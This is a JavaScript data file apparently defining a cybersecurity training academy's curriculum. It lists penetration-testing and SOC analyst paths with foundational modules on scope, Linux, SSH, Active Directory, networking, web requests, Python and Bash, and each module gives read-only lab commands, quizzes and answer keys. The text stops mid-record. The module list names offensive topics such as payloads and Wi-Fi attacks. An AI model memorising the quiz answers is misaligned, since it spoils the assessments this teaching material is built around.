(function(global){"use strict";global.CYBERQUEST_PRO_ACADEMY={
  "version": 2,
  "updated": "2026-12-30",
  "paths": [
    {
      "id": "penetration-tester",
      "type": "job",
      "title": "Penetration Testing",
      "level": "Fundamental → Advanced",
      "duration": "350+ guided hours",
      "summary": "A complete authorised offensive-security curriculum: shared technical foundations, Kali, discovery, enumeration, web/API testing, exploitation validation, password attacks, shells, pivoting, Linux/Windows/AD and advanced wireless assessment.",
      "modules": [
        "security-foundations",
        "linux-fundamentals",
        "linux-admin-ssh",
        "windows-ad-foundations",
        "networking-foundations",
        "web-requests-apis",
        "python-security",
        "bash-automation",
        "pentest-methodology",
        "assessment-setup",
        "file-transfers",
        "shells-payloads",
        "metasploit-framework",
        "pivoting-tunneling",
        "password-attacks",
        "login-brute-forcing",
        "nmap-enumeration",
        "service-enumeration",
        "web-proxy",
        "web-recon-ffuf",
        "traffic-assessment",
        "web-auth-access",
        "injection-sqlmap",
        "sql-injection-fundamentals",
        "xss-attacks",
        "web-attacks",
        "web-vulnerability-classes",
        "file-inclusion",
        "file-upload-attacks",
        "command-injection",
        "password-auditing",
        "linux-privilege",
        "active-directory-testing",
        "windows-privilege",
        "enterprise-networks",
        "wireless-assessment",
        "wifi-wps-attacks",
        "wifi-wep-attacks",
        "wifi-wpa-wpa2-attacks",
        "wifi-evil-twin-attacks",
        "wifi-wpa3-attacks",
        "wifi-captive-portals",
        "wifi-password-cracking",
        "wifi-tools-techniques",
        "pentest-reporting",
        "wifi-corporate-networks",
        "common-applications"
      ],
      "assessments": 47,
      "reward": "Penetration Testing portfolio",
      "prerequisites": []
    },
    {
      "id": "soc-analyst",
      "type": "job",
      "title": "SOC Analyst",
      "level": "Fundamental → Advanced",
      "duration": "260+ guided hours",
      "summary": "A complete defensive operations curriculum: shared foundations, telemetry, SIEM, network monitoring, IDS, Windows attack analysis, threat hunting, malware, digital forensics, incident response and professional reporting.",
      "modules": [
        "security-foundations",
        "linux-fundamentals",
        "linux-admin-ssh",
        "windows-ad-foundations",
        "networking-foundations",
        "web-requests-apis",
        "python-security",
        "bash-automation",
        "soc-operations",
        "soc-linux-telemetry",
        "soc-windows-telemetry",
        "siem-investigations",
        "network-analysis-zeek",
        "ids-suricata",
        "threat-hunting",
        "detection-engineering",
        "malware-forensics",
        "vulnerability-management",
        "incident-response-capstone"
      ],
      "assessments": 19,
      "reward": "SOC Analyst portfolio",
      "prerequisites": []
    }
  ],
  "modules": [
    {
      "id": "security-foundations",
      "path": "shared",
      "title": "Security foundations, scope and professional practice",
      "level": "Fundamental",
      "duration": "4–6 h",
      "summary": "Learn security objectives, risk, authorization and evidence handling before using security tools.",
      "prerequisites": [],
      "tools": [
        "CIA triad",
        "risk",
        "scope register",
        "evidence log"
      ],
      "sections": [
        {
          "id": "security-objectives",
          "title": "Security objectives, threats, vulnerabilities and risk",
          "theory": "Confidentiality concerns who can see information; integrity concerns whether data is changed correctly; availability concerns whether authorized users can access a service. A vulnerability is a weakness; a threat is a circumstance that may exploit it; risk combines likelihood and impact in context.",
          "deepDive": "Risk is not a scanner score alone. It depends on asset value, exposure, threat capability, exploit preconditions, existing controls and business consequences. Separate an observation, hypothesis, validated finding and incident conclusion.",
          "workflow": "Identify the asset and owner. State the security objective at risk. Describe threat event and weakness separately. List existing controls. Identify evidence required before claiming impact.",
          "commands": [
            {
              "command": "date -Is; hostname; whoami; id",
              "environment": "Kali native terminal",
              "purpose": "Record time, host and execution identity before an exercise.",
              "options": [
                "date -Is prints timestamp with timezone offset",
                "hostname prints configured host name",
                "whoami prints effective user",
                "id prints UID/GID and supplementary groups"
              ],
              "expected": "Timestamp, host, username and group identifiers; values vary by machine.",
              "boundary": "Read-only. Review and redact host/account identifiers before sharing."
            }
          ],
          "practice": "Choose one asset in your lab. Document owner, confidentiality/integrity/availability needs, one threat, one weakness and evidence needed before calling it real.",
          "defender": "Blue-team analysts use the same reasoning. An alert is an observation, not automatically an incident; document alternatives and confidence.",
          "quiz": {
            "question": "Which statement distinguishes vulnerability from risk?",
            "choices": [
              "A vulnerability is a weakness; risk evaluates likely impact in context",
              "They are identical",
              "Risk is only the CVSS number",
              "A vulnerability always means a breach"
            ],
            "correct": 0,
            "explanation": "A weakness can contribute to risk, but exposure, impact, threat and controls affect the decision."
          }
        },
        {
          "id": "scope-authorization",
          "title": "Authorization, scope and rules of engagement",
          "theory": "A professional penetration test is an authorized assessment of explicitly agreed assets and behaviours. Network reachability does not grant permission. Written approval should identify owner, exact targets, permitted methods, dates, source addresses, exclusions, data handling, contacts and stop conditions.",
          "deepDive": "A scope register distinguishes hostnames, IPs, apps, environments and third-party services. Rules of engagement specify rate limits, credential use, social engineering, denial-of-service exclusions, data access limits, evidence retention and emergency stop. If scope is unclear, stop active testing and request written clarification.",
          "workflow": "Verify target from lab configuration. Record exact target/port. Define prohibited actions and stop contact. Snapshot before state-changing work. Record time and actions.",
          "commands": [
            {
              "command": "curl --fail --silent --show-error http://127.0.0.1:8088/ -o /dev/null",
              "environment": "Kali native terminal → CyberQuest local web lab",
              "purpose": "Verify only the loopback web lab before testing.",
              "options": [
                "--fail treats HTTP errors as failure",
                "--silent suppresses progress",
                "--show-error keeps errors visible",
                "-o /dev/null discards the body"
              ],
              "expected": "No output and success status when local service responds.",
              "boundary": "Use only 127.0.0.1:8088. Never replace with a public or unrelated LAN target."
            }
          ],
          "practice": "Write rules of engagement for the local lab: owner, target, permitted routes, test window, source, request ceiling, exclusions, evidence location and stop rule.",
          "defender": "SOC tests should be coordinated with the owner, but defenders still validate their telemetry independently.",
          "quiz": {
            "question": "A reachable host is not in written scope. What is correct?",
            "choices": [
              "Scan because it responds",
              "Stop and request written clarification",
              "Assume same owner",
              "Try a harmless exploit"
            ],
            "correct": 1,
            "explanation": "Reachability is technical, not permission."
          }
        }
      ],
      "assessment": {
        "question": "What makes an assessment authorized?",
        "choices": [
          "A target answers ping",
          "Written permission and a defined scope from an authorized owner",
          "The tool has a safe mode",
          "The address is private"
        ],
        "correct": 1,
        "explanation": "Authorization and scope must be explicit."
      },
      "deliverable": "Scope register, rules of engagement and evidence-handling plan."
    },
    {
      "id": "linux-fundamentals",
      "path": "shared",
      "title": "Linux fundamentals and the Bash command line",
      "level": "Fundamental",
      "duration": "8–12 h",
      "summary": "Learn terminal, paths, files, permissions, users, processes, services and logs using actual Kali/Linux commands.",
      "prerequisites": [
        "security-foundations"
      ],
      "tools": [
        "Bash",
        "GNU coreutils",
        "find",
        "grep",
        "less",
        "stat",
        "man"
      ],
      "sections": [
        {
          "id": "terminal-shell-paths",
          "title": "Terminal, shell, command anatomy and filesystem paths",
          "theory": "A terminal emulator displays text and forwards keystrokes. Bash is the shell that parses a command line and starts programs. They are different components. A command normally has a program name, options and operands. Linux has one directory tree beginning at /. Absolute paths start with /; relative paths use the current directory.",
          "deepDive": "Bash performs quoting, variable expansion, wildcard expansion and redirection before invoking a program. Programs interpret their own options. Exit status zero conventionally means success; non-zero means error or another result. Dot means current directory and dot-dot means parent directory.",
          "workflow": "Open a terminal as your normal user. Run pwd, whoami, id and type -a. Use cd to move into home and create a practice folder. Read installed manuals with man pwd and man ls.",
          "commands": [
            {
              "command": "pwd; whoami; id; type -a bash python3",
              "environment": "Kali native Bash shell",
              "purpose": "Show working directory, identity, groups and command resolution.",
              "options": [
                "pwd prints working directory",
                "whoami prints effective username",
                "id shows UID/GID and supplementary groups",
                "type -a shows all matches in PATH"
              ],
              "expected": "Home path, account identity and executable paths; values depend on machine.",
              "boundary": "Read-only. Do not publish host/account details without review."
            }
          ],
          "practice": "Create ~/cyberquest-practice. Use pwd before/after cd. Create a filename containing spaces and inspect it using quoted path. Explain why cd /tmp and cd tmp differ.",
          "defender": "Analysts must record whether a command ran on Kali, a VM, a container or as root. The same path can refer to different resources.",
          "quiz": {
            "question": "Which component parses grep -n error auth.log?",
            "choices": [
              "Terminal emulator",
              "Bash parses the line; grep interprets its own options",
              "Filesystem",
              "Prompt"
            ],
            "correct": 1,
            "explanation": "The terminal forwards input; Bash parses and starts grep."
          }
        },
        {
          "id": "files-permissions-processes",
          "title": "Files, permissions, users, processes and services",
          "theory": "Linux permissions divide access among owner, group and others. For files, read accesses content, write changes it and execute runs it. For directories, read lists names, write changes entries and execute permits searching/traversal. Processes are running programs; services are background functions often supervised by systemd.",
          "deepDive": "Octal modes add read=4, write=2 and execute=1: 640 means owner read/write, group read and others no access. Effective access also depends on parent directories, ACLs, capabilities and mount policy. Use ps for processes, systemctl for services, ss for sockets and journalctl for logs.",
          "workflow": "Create a file inside practice folder. Inspect mode/owner with stat, set that file to 640 and verify. Inspect service and bounded log window in disposable VM.",
          "commands": [
            {
              "command": "stat -c '%A %a %U:%G %n' ~/cyberquest-practice/example.txt",
              "environment": "Kali native Bash shell",
              "purpose": "Display symbolic mode, octal mode, owner, group and path.",
              "options": [
                "-c selects format",
                "%A symbolic mode",
                "%a octal mode",
                "%U:%G owner and group"
              ],
              "expected": "For 640, representative mode is -rw-r----- 640; owner/group vary.",
              "boundary": "Use a file you created. Never recursively change system directories."
            },
            {
              "command": "ps -eo pid,ppid,user,stat,etime,cmd --sort=-%cpu | head -n 12",
              "environment": "Kali native Bash shell",
              "purpose": "Show bounded process sample ordered by CPU.",
              "options": [
                "-e all processes",
                "-o choose columns",
                "--sort=-%cpu descending CPU",
                "head -n 12 first twelve lines"
              ],
              "expected": "Header and up to eleven process rows.",
              "boundary": "Read-only; command lines may contain secrets."
            }
          ],
          "practice": "Compare 600, 640 and 644. Identify one listening socket on your lab VM with ss -tulpn and record address/port/process. Do not stop it.",
          "defender": "Privilege reviews and service baselines are core SOC tasks. Capture identity, path, owner and supporting logs before conclusions.",
          "quiz": {
            "question": "What does execute permission on a directory allow?",
            "choices": [
              "Run every file",
              "Search/traverse the path",
              "Change file ownership",
              "List names automatically"
            ],
            "correct": 1,
            "explanation": "Directory execute permits traversal; read permits listing names."
          }
        }
      ],
      "assessment": {
        "question": "Why learn paths, permissions and process context before tools?",
        "choices": [
          "Tools cannot run otherwise",
          "They explain which host, identity and resource a command affects",
          "They replace authorization",
          "They detect vulnerabilities"
        ],
        "correct": 1,
        "explanation": "Tools execute within a particular host and account context."
      },
      "deliverable": "Command-line notebook, permission calculations and process/service baseline."
    },
    {
      "id": "linux-admin-ssh",
      "path": "shared",
      "title": "Linux administration, SSH and hardening",
      "level": "Fundamental → Intermediate",
      "duration": "8–12 h",
      "summary": "Learn package provenance, accounts, SSH, services, scheduled tasks and privilege boundaries. Begin read-only; change disposable guests only.",
      "prerequisites": [
        "linux-fundamentals"
      ],
      "tools": [
        "APT",
        "SSH",
        "sudo",
        "systemd",
        "getcap",
        "getfacl"
      ],
      "sections": [
        {
          "id": "apt-package-provenance",
          "title": "APT repositories, package state and tool versions",
          "theory": "Kali is a rolling distribution. APT installs packages from configured repositories and resolves dependencies. Package indexes, installed versions and repository candidates are distinct. Distribution package versions may include backported security fixes.",
          "deepDive": "apt update refreshes repository metadata; apt-cache policy shows candidates/origins; dpkg-query inspects installed packages. Review package transactions and avoid unknown repositories or unreviewed root installers.",
          "workflow": "Read release metadata. Inspect candidates for tools needed next. Record installed versions and package sources before changing the host.",
          "commands": [
            {
              "command": "cat /etc/os-release; apt-cache policy nmap wireshark zeek suricata; dpkg-query -W nmap",
              "environment": "Kali native terminal",
              "purpose": "Identify release and inspect tool package candidates/installed state.",
              "options": [
                "cat reads release file",
                "apt-cache policy shows candidate and repository priority",
                "dpkg-query -W queries installed packages"
              ],
              "expected": "Release metadata and package candidate tables; availability varies.",
              "boundary": "Read-only. Review package/repository origin before installing."
            }
          ],
          "practice": "Build tool inventory for Nmap, ffuf, Burp, SQLMap, Hashcat, Wireshark, Zeek, Suricata, YARA and Python. Record version, source and intended module.",
          "defender": "Defenders track package provenance and patch state. Pentesters record exact versions for reproducibility.",
          "quiz": {
            "question": "What does apt update do?",
            "choices": [
              "Install all upgrades",
              "Refresh repository indexes",
              "Remove old kernels",
              "Start services"
            ],
            "correct": 1,
            "explanation": "Refreshing package indexes and installing upgrades are separate."
          }
        },
        {
          "id": "ssh-keys-remote-access",
          "title": "SSH host keys, user authentication and remote administration",
          "theory": "SSH creates an encrypted remote session. The server host key authenticates the endpoint to the client; a user's password or key authenticates the client to the server. A host-key prompt is not a password prompt. Verify fingerprint through trusted channel before accepting it.",
          "deepDive": "ssh -p selects port; -i selects private identity file; -v enables diagnostics. ssh-keygen creates keys; scp transfers files. Protect private keys with passphrases and restrictive permissions. Never paste private keys into chat, reports or source control.",
          "workflow": "Create dedicated lab key. Configure private host-only Linux VM. Verify fingerprint independently. Connect, run hostname/whoami/id and disconnect. Transfer harmless note file only.",
          "commands": [
            {
              "command": "ssh-keygen -t ed25519 -f ~/.ssh/cyberquest_lab_ed25519",
              "environment": "Kali native terminal",
              "purpose": "Generate dedicated Ed25519 keypair for private VM.",
              "options": [
                "-t ed25519 selects algorithm",
                "-f selects output path"
              ],
              "expected": "Creates private and .pub files and prints fingerprint.",
              "boundary": "Use passphrase; check existing key before overwriting."
            },
            {
              "command": "ssh -i ~/.ssh/cyberquest_lab_ed25519 labuser@192.168.56.20",
              "environment": "Kali terminal → your own host-only Linux VM",
              "purpose": "Connect to lab account using dedicated key.",
              "options": [
                "-i selects identity file",
                "labuser is remote account",
                "192.168.56.20 is an example; use your verified guest IP"
              ],
              "expected": "Remote shell when VM/key are configured.",
              "boundary": "Use only your own VM and verify host key first."
            }
          ],
          "practice": "Connect to your VM. Run hostname, whoami, id and ip -br addr remotely. Explain which system runs each command.",
          "defender": "SOC monitors new SSH keys, unusual sources, auth failures and authorized_keys changes.",
          "quiz": {
            "question": "What does a trusted SSH host-key fingerprint establish?",
            "choices": [
              "User password",
              "Remote server identity",
              "User sudo access",
              "OS is patched"
            ],
            "correct": 1,
            "explanation": "Host-key verification helps avoid connecting securely to an impostor server."
          }
        }
      ],
      "assessment": {
        "question": "Why is native Kali terminal not a disposable lab?",
        "choices": [
          "It has no shell",
          "It runs with host-user permissions and no automatic rollback",
          "It is a screenshot",
          "It cannot access files"
        ],
        "correct": 1,
        "explanation": "A native shell can change the real host; destructive exercises belong in VMs/containers."
      },
      "deliverable": "Package inventory, SSH VM connection and least-privilege review."
    },
    {
      "id": "windows-ad-foundations",
      "path": "shared",
      "title": "Windows, PowerShell and Active Directory foundations",
      "level": "Fundamental → Intermediate",
      "duration": "10–14 h",
      "summary": "Learn Windows accounts, processes, services, PowerShell, Event Logs and AD protocols before specialist testing/SOC.",
      "prerequisites": [
        "security-foundations"
      ],
      "tools": [
        "PowerShell",
        "Event Viewer",
        "Sysmon",
        "AD DS",
        "LDAP",
        "Kerberos"
      ],
      "sections": [
        {
          "id": "windows-powershell",
          "title": "Windows identities, processes, services and PowerShell",
          "theory": "Windows has local/domain accounts, groups, services, tasks, registry and event channels. PowerShell is a shell/scripting language. Its pipeline commonly passes structured .NET objects; Bash pipelines commonly pass text/bytes. Elevated and standard user sessions have different privilege.",
          "deepDive": "whoami /all displays current token; Get-Process and Get-Service inspect processes/services; Get-WinEvent reads event channels. Check image path, parent, command line, account and start time; process name alone does not prove legitimacy.",
          "workflow": "Use private Windows VM. Inspect current identity/groups, list processes/services without stopping them, read bounded event log.",
          "commands": [
            {
              "command": "whoami /all; Get-Service | Sort-Object Status,Name | Format-Table -AutoSize",
              "environment": "Windows lab VM PowerShell",
              "purpose": "Inspect current token and list services.",
              "options": [
                "/all includes groups and privileges",
                "Get-Service returns service objects",
                "Sort-Object orders fields",
                "Format-Table renders output"
              ],
              "expected": "Token details and service table; depends on VM.",
              "boundary": "Use private VM; do not stop unfamiliar host services."
            }
          ],
          "practice": "Create host baseline of OS build, account, groups, running services and process parent context.",
          "defender": "SOC uses Security/System/PowerShell and Sysmon events. Pentesters distinguish local from domain privilege.",
          "quiz": {
            "question": "What is an important PowerShell pipeline characteristic?",
            "choices": [
              "Passes structured objects",
              "Cannot filter",
              "Only works with text",
              "Runs as administrator by default"
            ],
            "correct": 0,
            "explanation": "PowerShell cmdlets commonly pass objects through the pipeline."
          }
        },
        {
          "id": "active-directory-protocols",
          "title": "Active Directory, DNS, LDAP, Kerberos and Group Policy",
          "theory": "Active Directory Domain Services centrally manages identities, computers, groups, policies and resources. Domain controllers host directory services and commonly DNS/Kerberos. LDAP queries directory objects; Kerberos issues authentication tickets; Group Policy applies configuration to domain members.",
          "deepDive": "SPNs identify service instances. Nested groups, ACLs, delegation, service identities, certificate templates and trust direction influence effective access. A graph is a lead; verify collection freshness and actual permissions before concluding a path is exploitable.",
          "workflow": "Build private CyberQuest AD domain with licensed/evaluation media. Confirm isolated network/no NAT. Identify domain/DNS/DC/client. Read-only enumerate current identity.",
          "commands": [
            {
              "command": "whoami /upn; whoami /groups; nltest /dsgetdc:cyberquest.test",
              "environment": "Windows AD lab client",
              "purpose": "Inspect domain identity/groups and locate private DC.",
              "options": [
                "/upn prints UPN",
                "/groups lists groups",
                "/dsgetdc locates domain controller"
              ],
              "expected": "Identity and DC details if domain configured.",
              "boundary": "Use only private CyberQuest domain, never employer/school domain."
            }
          ],
          "practice": "Draw client→DNS→DC. Identify standard user, service account and privileged group; justify least privilege.",
          "defender": "SOC maps directory enumeration, group changes, logons and Kerberos/NTLM to telemetry.",
          "quiz": {
            "question": "What role does DNS play in AD?",
            "choices": [
              "Replaces authentication",
              "Helps clients locate domain services/controllers",
              "Stores plaintext passwords",
              "Encrypts LDAP"
            ],
            "correct": 1,
            "explanation": "DNS records and name resolution help clients locate AD infrastructure."
          }
        }
      ],
      "assessment": {
        "question": "Why use a private AD domain for exercises?",
        "choices": [
          "AD is fictional",
          "Directory changes affect authentication/access across systems",
          "PowerShell cannot change AD",
          "DNS is unrelated"
        ],
        "correct": 1,
        "explanation": "A domain controller is shared identity infrastructure and requires isolation."
      },
      "deliverable": "Windows baseline, private AD topology and least-privilege identity map."
    },
    {
      "id": "networking-foundations",
      "path": "shared",
      "title": "Networking fundamentals and packet flow",
      "level": "Fundamental",
      "duration": "8–12 h",
      "summary": "Understand addressing, CIDR, routes, Ethernet, TCP/UDP, DNS, HTTP, TLS and packet visibility.",
      "prerequisites": [
        "linux-fundamentals"
      ],
      "tools": [
        "iproute2",
        "ss",
        "dig",
        "curl",
        "tcpdump",
        "Wireshark",
        "TShark"
      ],
      "sections": [
        {
          "id": "addressing-routing-ports",
          "title": "Ethernet, IP, CIDR, routes and ports",
          "theory": "Ethernet/Wi-Fi carries frames locally; IP moves packets between networks; TCP/UDP transport data between endpoints identified by IP and port. Routers choose next hop. Firewalls filter traffic; NAT can rewrite address/port values.",
          "deepDive": "CIDR defines network prefix. TCP uses SYN/SYN-ACK/ACK; UDP sends datagrams without that handshake. ARP resolves IPv4 next-hop link addresses; IPv6 uses Neighbor Discovery. A port number alone does not identify an application.",
          "workflow": "Inspect interfaces, routes and sockets. Classify loopback/private/public IPs. Draw path to local web lab at 127.0.0.1:8088.",
          "commands": [
            {
              "command": "ip -br addr; ip route; ss -tulpn",
              "environment": "Kali native terminal",
              "purpose": "Inspect interfaces, routes and TCP/UDP listeners.",
              "options": [
                "ip -br addr brief addresses",
                "ip route configured routes",
                "ss -t TCP; -u UDP; -l listening; -p process; -n numeric"
              ],
              "expected": "Interface/route/socket tables; values are host-specific.",
              "boundary": "Read-only. Redact public IP/MAC and process info before sharing."
            }
          ],
          "practice": "Document interface/CIDR/default gateway/DNS resolver and three listeners. Explain why 127.0.0.1 is not another laptop.",
          "defender": "SOC uses flows and packets for endpoints, direction, protocol, duration and unusual connections.",
          "quiz": {
            "question": "Which layer uses TCP/UDP ports?",
            "choices": [
              "Physical",
              "Data link",
              "Transport",
              "Presentation"
            ],
            "correct": 2,
            "explanation": "TCP/UDP are transport protocols and use ports to identify process endpoints."
          }
        },
        {
          "id": "dns-http-tls",
          "title": "DNS, HTTP, TLS and capture limits",
          "theory": "DNS resolves names to records. HTTP request has method, target, headers and optional body; response has status, headers and optional content. HTTPS protects HTTP with TLS. TLS does not repair broken authorization or injection.",
          "deepDive": "Cookies may hold bearer IDs. 401/403 are clues whose meaning depends on app. Passive capture of HTTPS reveals metadata/handshake details but normally not application body without authorized decryption.",
          "workflow": "Resolve documentation hostname, inspect local response headers, capture local session and identify protocol layers.",
          "commands": [
            {
              "command": "dig +short example.com; curl -sS -D - -o /dev/null http://127.0.0.1:8088/",
              "environment": "Kali native terminal",
              "purpose": "Resolve documentation domain and inspect local-lab response headers.",
              "options": [
                "+short concise DNS answers",
                "-sS suppress progress/show errors",
                "-D - display response headers",
                "-o /dev/null discard body"
              ],
              "expected": "DNS varies; HTTP depends on local lab state.",
              "boundary": "Use example.com for DNS learning and loopback for HTTP."
            }
          ],
          "practice": "Capture local web lab with tcpdump/Wireshark. Identify five-tuple and one thing the capture cannot establish.",
          "defender": "SOC combines DNS, proxy, app and flow logs. Zeek conn/dns/http show different layers; TLS limits payload visibility.",
          "quiz": {
            "question": "What does TCP SYN without completed handshake prove?",
            "choices": [
              "Application compromised",
              "Connection attempt observed; app success not proved",
              "Credentials stolen",
              "DNS disabled"
            ],
            "correct": 1,
            "explanation": "A SYN is an attempt, not a completed session/request."
          }
        }
      ],
      "assessment": {
        "question": "Why create network baseline before enumeration?",
        "choices": [
          "Proves services safe",
          "Shows normal interfaces/routes/listeners so changes can be investigated",
          "Replaces authorization",
          "Disables firewall"
        ],
        "correct": 1,
        "explanation": "A baseline gives context to offensive and defensive work."
      },
      "deliverable": "Network baseline and annotated local PCAP."
    },
    {
      "id": "web-requests-apis",
      "path": "shared",
      "title": "Web applications, HTTP requests and APIs",
      "level": "Fundamental",
      "duration": "6–9 h",
      "summary": "Understand browser/server/API/database flow, requests, authentication, sessions and server-side authorization.",
      "prerequisites": [
        "networking-foundations"
      ],
      "tools": [
        "Firefox Developer Tools",
        "curl",
        "Burp Suite Community",
        "OWASP ZAP"
      ],
      "sections": [
        {
          "id": "web-architecture",
          "title": "Browser, reverse proxy, application, API and database",
          "theory": "A browser sends requests to a server/reverse proxy. Server routes to app code, which can query databases or call services. Frontend is not a trust boundary: clients can change requests and call APIs directly. Server validates input, authenticates and authorizes every object/action.",
          "deepDive": "Requests include method/path/query/headers/cookies/body; responses include status/headers/body. Reverse proxies may terminate TLS or change routing. Record full request context before testing business logic.",
          "workflow": "Start local web-security lab. Inspect request in DevTools. Draw browser→server→Python app→SQLite flow.",
          "commands": [
            {
              "command": "curl -i http://127.0.0.1:8088/",
              "environment": "Kali native terminal → local web lab",
              "purpose": "Request lab home page and include HTTP headers.",
              "options": [
                "-i includes response headers"
              ],
              "expected": "HTTP status, headers and HTML if service running.",
              "boundary": "Loopback only. App uses synthetic records but executes as real local Python/SQLite service."
            }
          ],
          "practice": "Capture GET/POST and identify client-controlled fields versus server policy decisions.",
          "defender": "SOC correlates reverse-proxy, application and identity records; redact passwords/cookies.",
          "quiz": {
            "question": "Why is client-side validation insufficient?",
            "choices": [
              "Browsers cannot validate",
              "Client can send requests directly; server must validate and authorize",
              "Validation only for databases",
              "HTTPS prevents request changes"
            ],
            "correct": 1,
            "explanation": "Server is the security enforcement point."
          }
        },
        {
          "id": "cookies-sessions-authorization",
          "title": "HTTP methods, cookies, sessions and API authorization",
          "theory": "HTTP methods describe requested operation, not permission. Authentication establishes identity; authorization determines whether identity can perform an action on a specific object. Cookies may hold session identifiers. Logout must invalidate server-side session, not merely redirect.",
          "deepDive": "Cookie flags include HttpOnly, Secure and SameSite. Session IDs should rotate after login/privilege change, expire and revoke. Object-level checks evaluate principal, object and action on every API route.",
          "workflow": "Use only local demo accounts. Compare anonymous, student and admin access to /fixed/profile. Add actor=admin to URL and verify identity unchanged. Logout and test old session is rejected.",
          "commands": [
            {
              "command": "curl -i 'http://127.0.0.1:8088/fixed/profile?id=2'",
              "environment": "Kali native terminal → local web lab",
              "purpose": "Request protected profile without a session.",
              "options": [
                "-i includes status/headers",
                "quoted URL preserves query"
              ],
              "expected": "Expected 401 unauthenticated per lab guide.",
              "boundary": "Only disclosed synthetic training accounts/records; never reuse demo passwords."
            }
          ],
          "practice": "Create authorization matrix for anonymous/student/admin; verify expected 401/403/200 and explain why query string cannot override server identity.",
          "defender": "SOC records principal, object/action, route and decision while redacting session tokens.",
          "quiz": {
            "question": "What should logout do?",
            "choices": [
              "Only redirect",
              "Invalidate server-side session so old token is rejected",
              "Keep token valid",
              "Rename cookie"
            ],
            "correct": 1,
            "explanation": "Redirect does not revoke bearer credential."
          }
        }
      ],
      "assessment": {
        "question": "What property does object-level authorization enforce?",
        "choices": [
          "Hides identifiers",
          "Verifies principal may access specific object/action",
          "Encrypts URL",
          "Validates styling"
        ],
        "correct": 1,
        "explanation": "Identifier selects object; server policy decides access."
      },
      "deliverable": "Request map and tested authorization matrix."
    },
    {
      "id": "python-security",
      "path": "shared",
      "title": "Python programming for security work",
      "level": "Fundamental → Advanced",
      "duration": "14–22 h",
      "summary": "Progress from Python basics to file parsing, structured events, hashing, HTTP and packet analysis automation.",
      "prerequisites": [
        "linux-fundamentals",
        "networking-foundations"
      ],
      "tools": [
        "CPython",
        "venv",
        "argparse",
        "pathlib",
        "csv",
        "json",
        "hashlib",
        "requests",
        "Scapy",
        "dpkt",
        "pytest"
      ],
      "sections": [
        {
          "id": "python-language-basics",
          "title": "Python interpreter, variables, types and control flow",
          "theory": "Python is a language executed by an interpreter. Variables bind names to objects. Types include int/float/str/bool/list/tuple/dict/set. Conditions select behaviour; loops repeat work; functions group reusable logic.",
          "deepDive": "Indentation defines blocks. input() returns text, so numeric values need conversion/validation. Exceptions such as ValueError and FileNotFoundError should be handled deliberately. A venv isolates Python packages but does not sandbox OS/network.",
          "workflow": "Create venv, run a script, validate a port string, test letters/blank/0/443/65535/70000.",
          "commands": [
            {
              "command": "python3 -m venv .venv && source .venv/bin/activate && python -c 'import sys; print(sys.executable)'",
              "environment": "Kali native terminal in project directory",
              "purpose": "Create/activate project venv and print interpreter path.",
              "options": [
                "-m venv runs environment creator",
                "&& proceeds after success",
                "source activates current shell",
                "-c executes expression"
              ],
              "expected": "Interpreter path points inside .venv/bin.",
              "boundary": "Use project under home. Never use sudo pip."
            }
          ],
          "practice": "Write validate_port.py that converts input, rejects invalid/range errors and returns useful exit code. Add tests.",
          "defender": "Security scripts must validate addresses, paths, fields and response sizes before requests/reports.",
          "quiz": {
            "question": "What does venv isolate?",
            "choices": [
              "Kernel",
              "Project Python package installations",
              "Whole host/network",
              "Home directory"
            ],
            "correct": 1,
            "explanation": "venv isolates dependencies, not OS access."
          }
        },
        {
          "id": "python-files-http-pcap",
          "title": "Files, JSON/CSV, hashes, HTTP and packet libraries",
          "theory": "Security evidence includes logs, CSV inventories, JSON/JSONL and PCAP metadata. Use format-aware parsers. pathlib handles paths; csv handles quoted rows; json parses structures; hashlib computes digests. requests/httpx handle HTTP; Scapy/dpkt packets; PyShark uses TShark; pandas can require memory.",
          "deepDive": "Read large files line-by-line and preserve source line numbers. JSONL is one JSON record per line. Bound HTTP timeouts and target allowlists. Hash comparisons verify bytes, not provenance. Pin dependencies in per-project venv; test malformed inputs.",
          "workflow": "Build inventory script recording relative path, size, SHA-256; parse JSONL and write CSV; report malformed rows; test missing files/mismatches.",
          "commands": [
            {
              "command": "sha256sum labs/python/sample_auth.log; python3 -c 'import json; print(json.loads(\"{\\\"result\\\":\\\"failed\\\"}\"))'",
              "environment": "Kali native terminal at repo root",
              "purpose": "Hash training file and parse a JSON object.",
              "options": [
                "sha256sum computes digest",
                "python3 -c executes inline code",
                "json.loads parses document"
              ],
              "expected": "Digest and Python dictionary.",
              "boundary": "Use training/authorized evidence only; keep original unchanged."
            }
          ],
          "practice": "Test empty input, malformed JSONL, missing columns, invalid IPs, timeout and hash mismatch; record parser/library versions.",
          "defender": "SOC parsers count valid/malformed rows. Pentest scripts bound requests and preserve original output.",
          "quiz": {
            "question": "What does matching SHA-256 establish?",
            "choices": [
              "File benign",
              "Compared bytes match with high confidence",
              "Author known",
              "No compromise occurred"
            ],
            "correct": 1,
            "explanation": "Hash equality supports integrity comparison, not provenance."
          }
        }
      ],
      "assessment": {
        "question": "Which makes a security script dependable?",
        "choices": [
          "Hide errors",
          "Validate input, bound requests, preserve evidence and test edge cases",
          "Run root by default",
          "Overwrite source"
        ],
        "correct": 1,
        "explanation": "Reliable automation is bounded, transparent, testable and least-privileged."
      },
      "deliverable": "Tested evidence inventory and JSONL/CSV parser."
    },
    {
      "id": "bash-automation",
      "path": "shared",
      "title": "Bash scripting and command-line automation",
      "level": "Fundamental → Intermediate",
      "duration": "6–9 h",
      "summary": "Build safe repeatable shell scripts using quoting, exit status, loops, pipelines and text-processing tools.",
      "prerequisites": [
        "linux-fundamentals"
      ],
      "tools": [
        "Bash",
        "grep",
        "awk",
        "sed",
        "find",
        "sort",
        "jq",
        "sha256sum"
      ],
      "sections": [
        {
          "id": "quoting-exit-status",
          "title": "Quoting, variables, exit status and control flow",
          "theory": "Bash expands variables, command substitution and wildcards before starting programs. Quoting prevents word splitting and unwanted wildcard expansion. Single quotes preserve literal text; double quotes permit variables but keep the expansion a single argument.",
          "deepDive": "&& runs next command on success; || on failure. Pipelines connect stdout/stdin. By default status may reflect only final command; set -o pipefail exposes earlier pipeline failures. set -e has exceptions and is not universal error handling.",
          "workflow": "Create filename with spaces. Store in variable and use quoted expansion. Use if statement for missing input. Test valid/invalid paths.",
          "commands": [
            {
              "command": "set -o pipefail; grep -n 'failed' ~/cyberquest-practice/example.log | sort | head -n 10",
              "environment": "Kali native terminal",
              "purpose": "Search, sort and display bounded practice-log matches.",
              "options": [
                "set -o pipefail propagates earlier failure",
                "grep -n adds line numbers",
                "sort orders output",
                "head -n 10 limits display"
              ],
